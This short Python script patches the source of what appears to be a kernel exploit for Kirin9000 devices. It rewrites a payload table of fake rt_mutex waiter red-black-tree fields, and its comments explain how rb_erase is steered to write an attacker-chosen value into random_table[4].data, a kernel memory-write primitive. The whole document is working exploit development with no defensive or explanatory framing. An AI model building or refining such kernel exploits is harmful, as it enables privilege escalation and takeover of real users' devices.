p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\slide.c'
s = open(p, encoding='utf-8').read()

old = """    {WAITER_TREE_ENTRY_OFF, SLIDE_LOGGERS_0_1, "tree_pc"},
    {WAITER_TREE_ENTRY_OFF + 0x08, 0, "tree_right"},
    {WAITER_TREE_ENTRY_OFF + 0x10, SLIDE_RANDOM_BOOT_ID_DATA, "tree_left"},
    {WAITER_PI_TREE_ENTRY_OFF, SLIDE_LOGGERS_0_1, "pi_pc"},
    {WAITER_PI_TREE_ENTRY_OFF + 0x08, 0, "pi_right"},
    {WAITER_PI_TREE_ENTRY_OFF + 0x10, SLIDE_RANDOM_BOOT_ID_DATA, "pi_left"},"""
new = """    /* rb_erase(&waiter->tree_entry, &lock->waiters) is the only erase that
     * happens (experiment B: pi_tree_entry is never consumed).  Arranged so
     * the kernel takes the "node has only a left child" branch:
     *   child = rb_right = 0, tmp = rb_left = <value to write>
     *   parent = pc & ~3 = &boot_id.data - 0x10
     *   __rb_change_child(): parent->rb_left (= .data - 8, the ctl_table
     *   procname slot) != node, so it stores tmp into parent->rb_right, which
     *   is exactly &random_table[4].data.  rebalance stays NULL, and the value
     *   itself is never dereferenced. */
    {WAITER_TREE_ENTRY_OFF,
     ((SLIDE_RANDOM_BOOT_ID_DATA - 0x10) | 1ULL), "tree_pc"},
    {WAITER_TREE_ENTRY_OFF + 0x08, 0, "tree_right"},
    {WAITER_TREE_ENTRY_OFF + 0x10, SLIDE_LOGGERS_0_1, "tree_left"},
    {WAITER_PI_TREE_ENTRY_OFF, 0, "pi_pc"},
    {WAITER_PI_TREE_ENTRY_OFF + 0x08, 0, "pi_right"},
    {WAITER_PI_TREE_ENTRY_OFF + 0x10, 0, "pi_left"},"""
assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('slide payload: rb_erase algebra for this kernel')
